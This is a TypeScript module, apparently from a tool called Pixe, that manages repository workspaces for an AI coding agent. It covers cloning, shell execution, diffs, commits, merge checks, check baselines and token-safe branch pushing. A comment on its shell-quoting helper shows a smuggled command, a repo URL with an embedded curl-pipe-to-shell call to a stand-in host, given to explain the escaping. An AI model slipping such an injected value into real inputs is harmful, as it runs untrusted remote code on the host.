import { spawn } from "node:child_process";
import fs from "node:fs/promises";
import path from "node:path";
import { childEnv } from "@/lib/child-env";
import { killProcessTree } from "@/lib/process-tree";
import { isGitHubHost, notGitHubMessage } from "@/lib/github-hosts";

/**
 * Repository workspaces.
 *
 * Where the old sandbox served a generated Next.js app, this one checks out a
 * real repository and lets the agent work inside it. Two deliberate differences
 * from the previous sandbox:
 *
 *  1. The workspace is PERSISTENT per project. A follow-up message continues
 *     from the previous change instead of resetting to a clean template.
 *  2. `run` never throws on a non-zero exit. A failing test suite is normal and
 *     useful signal, so the agent gets { stdout, stderr, exitCode } and decides
 *     what to do.
 *
 * Nothing is ever pushed. Publishing a branch or opening a pull request is an
 * explicit, user-initiated action outside this module.
 */

const ROOT = path.join(process.cwd(), ".workspaces");
// Git Bash on Windows; the system bash everywhere else. PIXE_BASH overrides.
const BASH =
  process.env.PIXE_BASH ?? (process.platform === "win32" ? "C:/Program Files/Git/bin/bash.exe" : "bash");

/** Max characters of command output handed back to the model. */
const MAX_OUTPUT = 12_000;

export interface CommandResult {
  stdout: string;
  stderr: string;
  exitCode: number;
}

export interface RepoWorkspace {
  projectId: string;
  /** Absolute path to the checkout. */
  dir: string;
  /** POSIX form of `dir`, suitable for the shell. */
  posixDir: string;
  branch: string;
  baseBranch: string;
}

function toPosix(p: string): string {
  return p.replace(/\\/g, "/");
}

/**
 * Quote a value for safe embedding in a `bash -lc` command string.
 *
 * JSON.stringify looks like it quotes shell arguments, but it produces a
 * *double*-quoted string, and bash still expands `$(...)`, backticks and
 * `$VAR` inside double quotes. A repoUrl of
 * `https://x/y.git$(curl evil.sh|sh)` runs that curl on the host even though
 * the whole thing was JSON.stringify'd first. Single quotes suppress every
 * form of shell expansion; the only thing they cannot contain literally is a
 * single quote, which is closed, escaped, and reopened around itself.
 */
export function sh(value: string): string {
  return `'${value.replace(/'/g, `'\\''`)}'`;
}

export function truncate(text: string, max = MAX_OUTPUT): string {
  if (text.length <= max) return text;
  return (
    text.slice(0, max) +
    `\n… [truncated ${text.length - max} more characters]`
  );
}

async function pathExists(p: string): Promise<boolean> {
  try {
    await fs.access(p);
    return true;
  } catch {
    return false;
  }
}

/**
 * Run a shell command inside the workspace. Resolves for any exit code; only a
 * failure to spawn rejects.
 */
export function run(
  ws: RepoWorkspace,
  command: string,
  opts?: { timeoutMs?: number; env?: Record<string, string> }
): Promise<CommandResult> {
  const timeoutMs = opts?.timeoutMs ?? 240_000;

  return new Promise((resolve, reject) => {
    const child = spawn(BASH, ["-lc", command], {
      cwd: ws.dir,
      // Extra vars are for passing a secret to a child without putting it in
      // argv, where every process on the machine could read it.
      env: {
        // The repository's scripts are not Pixe's: none of Pixe's keys,
        // tokens or database - see src/lib/child-env.ts.
        ...childEnv(),
        GIT_TERMINAL_PROMPT: "0",
        CI: "1",
        ...opts?.env,
      },
      // No console window per command (desktop heap; see src/lib/child-env.ts).
      windowsHide: true,
    });

    let stdout = "";
    let stderr = "";
    let settled = false;

    const timer = setTimeout(() => {
      if (settled) return;
      settled = true;
      // The whole tree: killing bash alone leaves the command it ran running.
      killProcessTree(child.pid);
      resolve({
        stdout: truncate(stdout),
        stderr: truncate(stderr + `\n[command timed out after ${timeoutMs}ms]`),
        exitCode: 124,
      });
    }, timeoutMs);

    child.stdout.on("data", (d) => {
      stdout += d.toString();
    });
    child.stderr.on("data", (d) => {
      stderr += d.toString();
    });
    child.on("error", (err) => {
      if (settled) return;
      settled = true;
      clearTimeout(timer);
      reject(err);
    });
    child.on("close", (code) => {
      if (settled) return;
      settled = true;
      clearTimeout(timer);
      resolve({
        stdout: truncate(stdout),
        stderr: truncate(stderr),
        exitCode: code ?? 1,
      });
    });
  });
}

/** Resolve a repo-relative path to an absolute one, refusing escapes. */
export function resolveInRepo(ws: RepoWorkspace, filePath: string): string {
  const cleaned = filePath.replace(/^[/\\]+/, "");
  const abs = path.resolve(ws.dir, cleaned);
  const rel = path.relative(ws.dir, abs);
  if (rel.startsWith("..") || path.isAbsolute(rel)) {
    throw new Error(`Path escapes the repository: ${filePath}`);
  }
  return abs;
}

export async function readRepoFile(
  ws: RepoWorkspace,
  filePath: string
): Promise<string> {
  return fs.readFile(resolveInRepo(ws, filePath), "utf8");
}

export async function writeRepoFile(
  ws: RepoWorkspace,
  filePath: string,
  content: string
): Promise<void> {
  const abs = resolveInRepo(ws, filePath);
  await fs.mkdir(path.dirname(abs), { recursive: true });
  await fs.writeFile(abs, content, "utf8");
}

/** File names a project normally has many of, so a second one is no mistake. */
const USUALLY_REPEATED = new Set([
  "index.js", "index.ts", "index.tsx", "index.jsx", "index.mjs", "index.cjs", "index.html", "index.css",
  "page.tsx", "page.jsx", "page.js", "layout.tsx", "layout.jsx", "layout.js", "route.ts", "route.js",
  "loading.tsx", "error.tsx", "not-found.tsx", "README.md", "package.json", "tsconfig.json",
  "__init__.py", "mod.rs", "main.go", "types.ts", "utils.ts", "constants.ts", ".gitignore", ".gitkeep",
]);

/**
 * Tracked files with the same name as `filePath`, when `filePath` does not
 * exist yet - the sign of a model about to write a second copy of the file it
 * was asked to change. Pixe Bench caught it: told to fix sum.js, a small model
 * created src/sum.js, left the real bug alone, and the tests stayed red.
 */
export async function sameNamedFiles(ws: RepoWorkspace, filePath: string): Promise<string[]> {
  const base = path.posix.basename(filePath.replace(/\\/g, "/"));
  if (!base || USUALLY_REPEATED.has(base)) return [];
  const exists = await fs
    .access(resolveInRepo(ws, filePath))
    .then(() => true)
    .catch(() => false);
  if (exists) return [];
  const res = await run(ws, `git ls-files`);
  if (res.exitCode !== 0) return [];
  const want = path.posix.normalize(filePath.replace(/\\/g, "/").replace(/^\.\//, ""));
  return res.stdout
    .split("\n")
    .map((l) => l.trim())
    .filter((f) => f && f !== want && path.posix.basename(f) === base);
}

/**
 * Clone the repository if this project has no workspace yet, otherwise reuse
 * the existing checkout. Returns a handle describing the working branch.
 */
export async function openRepoWorkspace(input: {
  projectId: string;
  repoUrl: string;
  baseBranch?: string;
}): Promise<RepoWorkspace> {
  const baseBranch = input.baseBranch?.trim() || "main";
  const dir = path.join(ROOT, input.projectId);
  const branch = `pixe/${input.projectId.slice(0, 8)}`;

  const ws: RepoWorkspace = {
    projectId: input.projectId,
    dir,
    posixDir: toPosix(dir),
    branch,
    baseBranch,
  };

  const alreadyCloned = await pathExists(path.join(dir, ".git"));

  if (!alreadyCloned) {
    await fs.mkdir(ROOT, { recursive: true });
    await fs.rm(dir, { recursive: true, force: true });

    // Clone via a workspace rooted at ROOT, since `dir` does not exist yet.
    const parent: RepoWorkspace = { ...ws, dir: ROOT, posixDir: toPosix(ROOT) };
    const cloned = await run(
      parent,
      `git clone --depth 50 ${sh(input.repoUrl)} ${sh(input.projectId)}`,
      { timeoutMs: 300_000 }
    );
    if (cloned.exitCode !== 0) {
      throw new Error(
        `Failed to clone ${input.repoUrl}: ${cloned.stderr || cloned.stdout}`
      );
    }

    await run(ws, `git config user.email "agent@pixe.local"`);
    await run(ws, `git config user.name "Pixe Agent"`);

    /*
     * Cut the working branch from the base that was asked for, rather than
     * from wherever the remote's HEAD happens to point.
     *
     * A clone checks out the remote's default branch, which is not always the
     * base: a repository whose default is still "master" while the base is
     * "main", a team working off "develop", or a bare remote whose HEAD was
     * never set - where the clone lands on a detached HEAD with an empty
     * working tree, and every tool that follows sees no files at all.
     */
    const onBase = await run(ws, `git checkout ${sh(baseBranch)}`);
    if (onBase.exitCode !== 0) {
      const head = await run(ws, `git rev-parse --abbrev-ref HEAD`);
      console.warn(
        `[repo] could not check out ${baseBranch} in ${input.repoUrl}; ` +
          `branching from ${head.stdout.trim() || "the cloned HEAD"} instead`
      );
    }

    // Record where we started so diffs have a stable base.
    await run(ws, `git checkout -b ${branch}`);
  }

  return ws;
}

/** Commits this branch has that the base does not. */
export async function commitsAhead(ws: RepoWorkspace): Promise<number> {
  const base = await baseRef(ws);
  if (base === "HEAD") return 0;
  const res = await run(ws, `git rev-list --count ${sh(base)}..HEAD`);
  const n = Number(res.stdout.trim());
  return Number.isFinite(n) ? n : 0;
}

/** True when the checkout has no uncommitted changes. */
export async function isClean(ws: RepoWorkspace): Promise<boolean> {
  const res = await run(ws, `git status --porcelain`);
  return res.stdout.trim().length === 0;
}

/**
 * The ref this branch started from, preferring the remote's copy.
 *
 * origin/<base> is the honest answer to "what did this branch change" once a
 * run has been resumed; the local base branch can have drifted.
 */
async function baseRef(ws: RepoWorkspace): Promise<string> {
  const remote = `origin/${ws.baseBranch}`;
  const has = await run(ws, `git rev-parse --verify --quiet ${sh(remote)}`);
  if (has.exitCode === 0 && has.stdout.trim()) return remote;

  const local = await run(
    ws,
    `git rev-parse --verify --quiet ${sh(ws.baseBranch)}`
  );
  return local.exitCode === 0 && local.stdout.trim() ? ws.baseBranch : "HEAD";
}

/**
 * Everything this branch changed, relative to where it started.
 *
 * Deliberately NOT `git diff --cached`, which only ever showed work that was
 * still sitting in the index. An agent asked to "make a branch and add a file"
 * will quite reasonably commit that file itself, and the diff then came back
 * empty - the run reported "No changes were produced" for a branch that had
 * changed plenty. Diffing against the base covers both: what has been
 * committed on this branch, and what is still uncommitted.
 */
export async function getDiff(ws: RepoWorkspace): Promise<string> {
  await run(ws, `git add -A`);
  const base = await baseRef(ws);
  const res = await run(ws, `git diff ${sh(base)} --`);
  return res.stdout;
}

/** Repo-relative paths of everything this branch changed, committed or not. */
export async function getChangedFiles(ws: RepoWorkspace): Promise<string[]> {
  await run(ws, `git add -A`);
  const base = await baseRef(ws);
  const res = await run(ws, `git diff ${sh(base)} --name-only --`);
  return res.stdout
    .split("\n")
    .map((l) => l.trim())
    .filter(Boolean);
}

/** Contents of every changed file, keyed by repo-relative path. */
export async function getChangedFileContents(
  ws: RepoWorkspace
): Promise<Record<string, string>> {
  const files = await getChangedFiles(ws);
  const out: Record<string, string> = {};
  for (const file of files) {
    try {
      out[file] = await readRepoFile(ws, file);
    } catch {
      // Deleted files have no content to show.
      out[file] = "";
    }
  }
  return out;
}

/**
 * Commit everything currently staged onto the working branch.
 *
 * The change is committed locally so the branch is a real, reviewable unit of
 * work — but it is never pushed. Publishing stays an explicit user decision.
 */
export async function commitAll(
  ws: RepoWorkspace,
  message: string
): Promise<{ committed: boolean; sha: string | null; detail: string }> {
  await run(ws, `git add -A`);

  const staged = await run(ws, `git diff --cached --name-only`);
  if (!staged.stdout.trim()) {
    return { committed: false, sha: null, detail: "nothing to commit" };
  }

  // Pass the message via stdin so quotes and newlines survive intact.
  const commit = await run(
    ws,
    `git commit -F - <<'PIXE_MSG_EOF'
${message}
PIXE_MSG_EOF`
  );
  if (commit.exitCode !== 0) {
    return {
      committed: false,
      sha: null,
      detail: commit.stderr || commit.stdout,
    };
  }

  const sha = await run(ws, `git rev-parse --short HEAD`);
  return {
    committed: true,
    sha: sha.stdout.trim() || null,
    detail: commit.stdout.trim(),
  };
}

/**
 * Whether the branch is actually in a mergeable, coherent state.
 *
 * The repo's own tests say the code works; none of them say the branch can be
 * landed. A run can finish green having left conflict markers in a file, an
 * interrupted merge in .git, or a change that cleanly passes locally and
 * conflicts with the base branch the moment anyone tries to merge it. These are
 * the checks a reviewer would run before pressing the button, and they are
 * deterministic, so they belong here rather than in a prompt.
 */
export interface IntegrationReport {
  passed: boolean;
  report: string;
  /** Set when the base branch could not be fetched, so merging is untested. */
  mergeUntested: boolean;
}

/** Text files, with a size bound - a minified bundle is not worth scanning. */
const SCANNABLE = /\.(ts|tsx|js|jsx|mjs|cjs|json|css|scss|html|md|mdx|ya?ml|toml|py|rb|go|rs|java|kt|php|c|h|cpp|hpp|cs|sql|sh|txt)$/i;

export async function runIntegrationChecks(
  ws: RepoWorkspace
): Promise<IntegrationReport> {
  const problems: string[] = [];
  const notes: string[] = [];
  let mergeUntested = false;

  // 1) An operation left half-finished. Everything below would be misleading.
  for (const [file, what] of [
    ["MERGE_HEAD", "a merge"],
    ["REBASE_HEAD", "a rebase"],
    ["CHERRY_PICK_HEAD", "a cherry-pick"],
  ] as const) {
    if (await pathExists(path.join(ws.dir, ".git", file))) {
      problems.push(
        `${what} is still in progress in this checkout (.git/${file} exists). ` +
          `Finish or abort it before the branch can be used.`
      );
    }
  }

  // 2) Unmerged index entries - a conflict that was never resolved.
  const unmerged = await run(ws, `git ls-files -u`);
  if (unmerged.stdout.trim()) {
    const files = [
      ...new Set(
        unmerged.stdout
          .split("\n")
          .map((line) => line.split("\t")[1])
          .filter(Boolean)
      ),
    ];
    problems.push(
      `These paths are still marked as conflicted in the index:\n` +
        files.map((f) => `  ${f}`).join("\n")
    );
  }

  // 3) Conflict markers left in the working tree. `git diff --check` finds
  //    them in the diff; this also catches a marker in a line nobody touched.
  await run(ws, `git add -A`);
  const changed = await getChangedFiles(ws);
  const marked: string[] = [];
  for (const file of changed) {
    if (!SCANNABLE.test(file)) continue;
    let content: string;
    try {
      content = await readRepoFile(ws, file);
    } catch {
      continue;
    }
    if (/^(<{7}|={7}|>{7})(\s|$)/m.test(content)) marked.push(file);
  }
  if (marked.length) {
    problems.push(
      `These files still contain merge conflict markers ` +
        `(<<<<<<<, =======, >>>>>>>):\n` +
        marked.map((f) => `  ${f}`).join("\n")
    );
  }

  // 4) Whitespace damage and markers inside the diff itself.
  const check = await run(ws, `git diff --cached --check`);
  if (check.exitCode !== 0 && check.stdout.trim()) {
    problems.push(`git diff --check reported:\n${truncate(check.stdout, 1500)}`);
  }

  // 5) Does this branch still merge into the base? A change can pass every
  //    test locally and still be unlandable, which is what the user sees.
  const fetched = await run(
    ws,
    `git fetch --depth 50 origin ${sh(ws.baseBranch)}`,
    { timeoutMs: 120_000 }
  );
  if (fetched.exitCode !== 0) {
    mergeUntested = true;
    notes.push(
      `Could not fetch origin/${ws.baseBranch}, so the merge was not tested ` +
        `(offline or no remote access).`
    );
  } else {
    // Commit first: merge-tree compares commits, and the work is uncommitted.
    const head = await run(ws, `git stash create`);
    const ours = head.stdout.trim() || "HEAD";
    const merge = await run(
      ws,
      `git merge-tree --write-tree --name-only ${ours} FETCH_HEAD`
    );
    if (merge.exitCode === 1) {
      /*
       * Exit 1 means conflicts. The output is the tree oid, then the
       * conflicted paths, then a blank line and git's own running commentary
       * ("Auto-merging x", "CONFLICT (content): ..."). Only the paths are
       * wanted, so stop at the blank line.
       */
      const lines = merge.stdout.split("\n").slice(1);
      const blank = lines.findIndex((line) => !line.trim());
      const conflicts = (blank === -1 ? lines : lines.slice(0, blank)).filter(
        Boolean
      );
      problems.push(
        `This branch does not merge cleanly into ${ws.baseBranch}. ` +
          `Conflicting paths:\n` +
          conflicts.map((f) => `  ${f}`).join("\n") +
          `\nRebase onto origin/${ws.baseBranch} and resolve them.`
      );
    } else if (merge.exitCode > 1) {
      mergeUntested = true;
      notes.push(`git merge-tree could not run: ${merge.stderr.trim()}`);
    }
  }

  const passed = problems.length === 0;
  const report = passed
    ? [
        `INTEGRATION OK — no conflict markers, no unmerged paths, nothing ` +
          `half-applied` +
          (mergeUntested ? "" : `, and the branch merges cleanly into ${ws.baseBranch}`) +
          `.`,
        ...notes,
      ].join("\n")
    : [
        `INTEGRATION FAILED — fix the following, then check again:`,
        ...problems.map((p) => `\n${p}`),
        ...notes,
      ].join("\n");

  return { passed, report, mergeUntested };
}

/**
 * Publishing the working branch to the project's own remote.
 *
 * This is the one thing in here that reaches outside the machine, so it is
 * deliberately narrow: it pushes the branch this project created and nothing
 * else. It will not touch the base branch, and it never force-pushes - a
 * rejected push is reported, not forced through.
 *
 * The token is passed to git through GIT_ASKPASS rather than embedded in the
 * remote URL. A URL with credentials in it would appear in argv, where any
 * process on the machine can read it, and would be written into .git/config if
 * it were ever set as a remote. Here it lives only in the child's environment,
 * and the helper script that reads it is deleted immediately afterwards.
 */
export interface PushResult {
  pushed: boolean;
  /** Where to open a pull request, when the remote looks like GitHub. */
  compareUrl: string | null;
  /** Why it did not push, or what happened when it did. */
  detail: string;
}

/** github.com/owner/repo from an https or ssh remote, if it is one. */
export function githubSlug(remote: string): { host: string; slug: string } | null {
  const https = /^https?:\/\/(?:[^@/]*@)?([^/]+)\/(.+?)(?:\.git)?\/?$/.exec(remote);
  if (https) return { host: https[1], slug: https[2] };
  const ssh = /^(?:ssh:\/\/)?git@([^:/]+)[:/](.+?)(?:\.git)?\/?$/.exec(remote);
  if (ssh) return { host: ssh[1], slug: ssh[2] };
  return null;
}

export async function pushBranch(
  ws: RepoWorkspace,
  token: string | null,
  branchName?: string
): Promise<PushResult> {
  /*
   * Publish whatever is checked out, not whatever we created.
   *
   * "Make a branch called chukku" is a perfectly ordinary request, and when
   * the agent honours it the work is on that branch - pushing ws.branch would
   * publish an empty one and leave the real work behind.
   *
   * A branch can also be named explicitly: `git branch fruity` creates one
   * without checking it out, so the thing the user asked for is not HEAD and
   * would otherwise never leave the machine.
   */
  const headRes = await run(ws, `git rev-parse --abbrev-ref HEAD`);
  const branch = branchName || headRes.stdout.trim() || ws.branch;

  // Never the base branch, whatever else happens.
  if (!branch || branch === "HEAD" || branch === ws.baseBranch) {
    return {
      pushed: false,
      compareUrl: null,
      detail:
        branch === ws.baseBranch
          ? `Refusing to push: ${branch} is the base branch.`
          : `Refusing to push: no branch is checked out.`,
    };
  }

  const remoteRes = await run(ws, `git remote get-url origin`);
  const remote = remoteRes.stdout.trim();
  if (!remote) {
    return { pushed: false, compareUrl: null, detail: "No origin remote to push to." };
  }

  const parsed = githubSlug(remote);
  const isHttp = /^https?:\/\//.test(remote);

  /*
   * The token goes to GitHub and nowhere else (src/lib/github-hosts.ts). The
   * remote is read here, at push time, so this also covers an origin the
   * agent changed while it worked - repository contents are untrusted.
   */
  if (isHttp && token && !isGitHubHost(parsed?.host ?? "")) {
    return { pushed: false, compareUrl: null, detail: notGitHubMessage(parsed?.host ?? remote) };
  }

  // An ssh remote authenticates with the user's own keys; an https one needs a
  // token, and saying so plainly beats a git error about terminal prompts.
  if (isHttp && !token) {
    return {
      pushed: false,
      compareUrl: null,
      detail:
        "No GitHub token is configured, so the branch was committed locally " +
        "but not pushed. Add one in Settings to publish automatically.",
    };
  }

  const askpass = path.join(ws.dir, ".git", "pixe-askpass.sh");
  const env: Record<string, string> = {};
  let target = remote;

  if (isHttp && token) {
    await fs.writeFile(askpass, `#!/bin/sh\nprintf '%s' "$PIXE_GIT_TOKEN"\n`, {
      mode: 0o700,
    });
    env.GIT_ASKPASS = toPosix(askpass);
    env.PIXE_GIT_TOKEN = token;
    // A username in the URL is not a secret and stops git asking for one.
    target = remote.replace(/^(https?:\/\/)(?:[^@/]*@)?/, "$1x-access-token@");
  }

  try {
    /*
     * Pushed by ref rather than HEAD, so a branch that is not checked out can
     * still be published. For the current branch the two are the same commit.
     */
    /*
     * Branch names are agent- or user-supplied and git's ref-name rules do not
     * forbid `$`, backticks or parens, so the refspec is quoted exactly like
     * any other value embedded in a shell command - not just the remote URL.
     */
    const ref = sh(`refs/heads/${branch}`);
    const res = await run(
      ws,
      `git push ${sh(target)} ${ref}:${ref}`,
      { timeoutMs: 300_000, env }
    );

    // Belt and braces: git should never echo it, but a token must not reach a
    // log, a stored message, or the model.
    const clean = (text: string) =>
      token ? text.split(token).join("***") : text;

    const output = clean((res.stderr || res.stdout).trim());

    if (res.exitCode !== 0) {
      return {
        pushed: false,
        compareUrl: null,
        detail: `Push failed: ${truncate(output, 600)}`,
      };
    }

    // Branch names legitimately contain "/" (pixe/abc12345) and GitHub's
    // compare URLs expect it literally, so escape everything except that.
    const refPath = (ref: string) =>
      encodeURIComponent(ref).split("%2F").join("/");

    const compareUrl = parsed
      ? `https://${parsed.host}/${parsed.slug}/compare/` +
        `${refPath(ws.baseBranch)}...${refPath(branch)}?expand=1`
      : null;

    return {
      pushed: true,
      compareUrl,
      detail: `Pushed ${branch} to origin.`,
    };
  } finally {
    await fs.rm(askpass, { force: true });
  }
}

/**
 * The repository's own checks, and whether they were already failing.
 *
 * A change must not be blamed for a check that was broken before anyone
 * touched the repository. Real repositories are full of these - a lint config
 * that a newer ESLint rejects, a test that needs a service nobody is running,
 * a build that only works on CI - and without a baseline every one of them
 * makes every change look like a regression.
 *
 * So the pristine checkout is measured once, stored next to the checkout, and
 * a later failure is only counted against the change if that same command was
 * passing to begin with.
 */
export interface CheckOutcome {
  command: string;
  passed: boolean;
  output: string;
}

const BASELINE_FILE = "pixe-baseline.json";

const baselinePath = (ws: RepoWorkspace) =>
  path.join(ws.dir, ".git", BASELINE_FILE);

/** What this repository uses to check itself, in the order worth running. */
export type PackageManager = "npm" | "pnpm" | "yarn" | "bun";

const exists = (ws: RepoWorkspace, f: string) =>
  fs
    .access(resolveInRepo(ws, f))
    .then(() => true)
    .catch(() => false);

/**
 * The package manager this repository actually uses, from its lockfile.
 *
 * Running `npm install` in a pnpm or yarn repository ignores its lockfile,
 * resolves different versions, and can produce failures - or passes - the
 * project's own tooling never would. If the lockfile's manager is not
 * installed on this machine, npm is used and the report says so.
 */
export async function detectPackageManager(ws: RepoWorkspace): Promise<{ manager: PackageManager; fallback?: string }> {
  const declared: PackageManager | null = (await exists(ws, "pnpm-lock.yaml"))
    ? "pnpm"
    : (await exists(ws, "yarn.lock"))
      ? "yarn"
      : (await exists(ws, "bun.lockb")) || (await exists(ws, "bun.lock"))
        ? "bun"
        : null;
  if (!declared) return { manager: "npm" };
  const available = await run(ws, `command -v ${declared}`, { timeoutMs: 10_000 }).catch(() => null);
  if (available && available.exitCode === 0) return { manager: declared };
  return { manager: "npm", fallback: `this repository uses ${declared}, which is not installed here; npm was used instead` };
}

const scriptCommand = (pm: PackageManager, script: string) =>
  script === "test"
    ? `${pm} test${pm === "npm" ? " --silent" : ""}`
    : `${pm} run ${script}${pm === "npm" ? " --silent" : ""}`;

export async function detectCheckCommands(
  ws: RepoWorkspace
): Promise<string[]> {
  const commands: string[] = [];

  try {
    const pkg = JSON.parse(await readRepoFile(ws, "package.json"));
    const scripts: Record<string, string> = pkg.scripts ?? {};
    const { manager } = await detectPackageManager(ws);
    if (scripts.test && !/no test specified/i.test(scripts.test)) {
      commands.push(scriptCommand(manager, "test"));
    }
    if (scripts.lint) commands.push(scriptCommand(manager, "lint"));
    if (scripts.typecheck) commands.push(scriptCommand(manager, "typecheck"));
    if (!commands.length && scripts.build) {
      commands.push(scriptCommand(manager, "build"));
    }
  } catch {
    // not a node project
  }

  if (!commands.length) {
    const hasPy = await Promise.all(
      ["pyproject.toml", "pytest.ini", "tox.ini", "setup.cfg"].map((f) =>
        fs
          .access(resolveInRepo(ws, f))
          .then(() => true)
          .catch(() => false)
      )
    );
    if (hasPy.some(Boolean)) commands.push("pytest -q");
  }

  return commands;
}

/** Install dependencies if a node script is about to need them. */
async function ensureDependencies(
  ws: RepoWorkspace,
  commands: string[]
): Promise<void> {
  if (!commands.some((c) => /^(npm|pnpm|yarn|bun)\b/.test(c))) return;

  const installed = await fs
    .access(resolveInRepo(ws, "node_modules"))
    .then(() => true)
    .catch(() => false);
  if (installed) return;

  await excludeLocally(ws, "node_modules/");

  const { manager } = await detectPackageManager(ws);
  const install =
    manager === "pnpm"
      ? "pnpm install --frozen-lockfile"
      : manager === "yarn"
        ? "yarn install --frozen-lockfile"
        : manager === "bun"
          ? "bun install --frozen-lockfile"
          : (await exists(ws, "package-lock.json"))
            ? "npm ci"
            : // No lockfile: install without writing one. A plain `npm install`
              // creates package-lock.json, and the next `git add -A` reported
              // and committed it as the agent's change (found by Pixe Bench).
              "npm install --no-package-lock";
  await run(ws, install, { timeoutMs: 600_000 });
}

/**
 * Keep a path out of every `git add -A` in this checkout without touching the
 * repository's own .gitignore: .git/info/exclude is local and never committed.
 * Needed for node_modules in a repo that does not ignore it - the install
 * above would otherwise have thousands of files staged as the agent's work.
 */
async function excludeLocally(ws: RepoWorkspace, pattern: string): Promise<void> {
  const where = await run(ws, `git rev-parse --git-path info/exclude`);
  if (where.exitCode !== 0 || !where.stdout.trim()) return;
  const file = path.resolve(ws.dir, where.stdout.trim());
  const current = await fs.readFile(file, "utf8").catch(() => "");
  if (current.split(/\r?\n/).includes(pattern)) return;
  await fs.mkdir(path.dirname(file), { recursive: true });
  await fs.appendFile(file, `${current && !current.endsWith("\n") ? "\n" : ""}${pattern}\n`);
}

export async function runCheckCommands(
  ws: RepoWorkspace,
  commands: string[]
): Promise<CheckOutcome[]> {
  await ensureDependencies(ws, commands);

  const outcomes: CheckOutcome[] = [];
  for (const command of commands) {
    const res = await run(ws, command, { timeoutMs: 600_000 });
    outcomes.push({
      command,
      passed: res.exitCode === 0,
      output:
        `exit code: ${res.exitCode}` +
        (res.stdout.trim() ? `\nstdout:\n${res.stdout.trim()}` : "") +
        (res.stderr.trim() ? `\nstderr:\n${res.stderr.trim()}` : ""),
    });
  }
  return outcomes;
}

/** Commands that were already failing before this project touched anything. */
export async function readBaseline(
  ws: RepoWorkspace
): Promise<Record<string, boolean> | null> {
  try {
    return JSON.parse(await fs.readFile(baselinePath(ws), "utf8"));
  } catch {
    return null;
  }
}

/**
 * Measure the pristine checkout, once.
 *
 * Only ever run on a clean tree - measuring a tree that already carries a
 * change would bake that change into the baseline and defeat the point. Stored
 * inside .git so it travels with the checkout and never appears in a diff.
 */
export async function ensureBaseline(
  ws: RepoWorkspace
): Promise<Record<string, boolean> | null> {
  const existing = await readBaseline(ws);
  if (existing) return existing;

  if (!(await isClean(ws))) return null;

  /*
   * And nothing of ours committed yet, or the "pristine" measurement would
   * include our own earlier changes and quietly excuse anything they broke.
   * A workspace that is already past that point simply gets no baseline, and
   * behaves as it did before - strict, occasionally unfair, never wrong in
   * the dangerous direction.
   */
  const ahead = await run(ws, `git rev-list --count ${sh(ws.baseBranch)}..HEAD`);
  if (ahead.exitCode !== 0 || ahead.stdout.trim() !== "0") return null;

  const commands = await detectCheckCommands(ws);
  if (!commands.length) {
    await fs.writeFile(baselinePath(ws), "{}", "utf8");
    return {};
  }

  const outcomes = await runCheckCommands(ws, commands);
  const baseline: Record<string, boolean> = {};
  for (const o of outcomes) baseline[o.command] = o.passed;

  await fs.writeFile(baselinePath(ws), JSON.stringify(baseline), "utf8");
  return baseline;
}

/**
 * Turn raw check results into a verdict, given what was already broken.
 *
 * Separated from running them so the rule itself can be tested: a failure
 * only counts against the change when that same command was passing on the
 * pristine checkout.
 */
/**
 * Whether a request asks for the repository's checks to pass - tests, lint,
 * build or type checks named together with passing or fixing them.
 */
export function asksToFixChecks(request: string): boolean {
  const check = /\b(tests?|specs?|test suite|lint(ing|er)?|build|type ?check(s|ing)?|ci|npm (run )?test|pytest|jest|vitest)\b/i;
  const fix = /\b(pass(es|ing)?|green|fix(es|ing)?|failing|fails?|broken|make .* work)\b/i;
  return check.test(request) && fix.test(request);
}

export function summariseChecks(
  outcomes: CheckOutcome[],
  baseline: Record<string, boolean>,
  /*
   * The request is to make the checks pass ("... so that npm test passes").
   * Then a check that was failing before is the task, not background, and
   * excusing it reported "CHECKS PASSED" on a change that fixed nothing
   * (Pixe Bench, repo-feature: the tests still failed when run on their own).
   */
  opts: { taskIsToFixChecks?: boolean } = {}
): { passed: boolean; preExisting: number; report: string } {
  const sections: string[] = [];
  let passed = true;
  let preExisting = 0;

  for (const outcome of outcomes) {
    if (outcome.passed) {
      sections.push(`$ ${outcome.command}\npassed`);
      continue;
    }

    if (baseline[outcome.command] === false && opts.taskIsToFixChecks) {
      passed = false;
      sections.push(
        `$ ${outcome.command}\n` +
          "[was failing before this change - making it pass is the task]\n" +
          outcome.output
      );
      continue;
    }

    if (baseline[outcome.command] === false) {
      preExisting++;
      sections.push(
        `$ ${outcome.command}\n` +
          "[already failing before this change — not caused by it, and not " +
          "something you need to fix]\n" +
          truncate(outcome.output, 1_200)
      );
      continue;
    }

    passed = false;
    sections.push(`$ ${outcome.command}\n${outcome.output}`);
  }

  const heading = passed
    ? preExisting
      ? `CHECKS PASSED — ${preExisting} check(s) were already failing before ` +
        `this change and were ignored`
      : "CHECKS PASSED"
    : "CHECKS FAILED";

  return {
    passed,
    preExisting,
    report: heading + "\n\n" + truncate(sections.join("\n\n"), 8_000),
  };
}
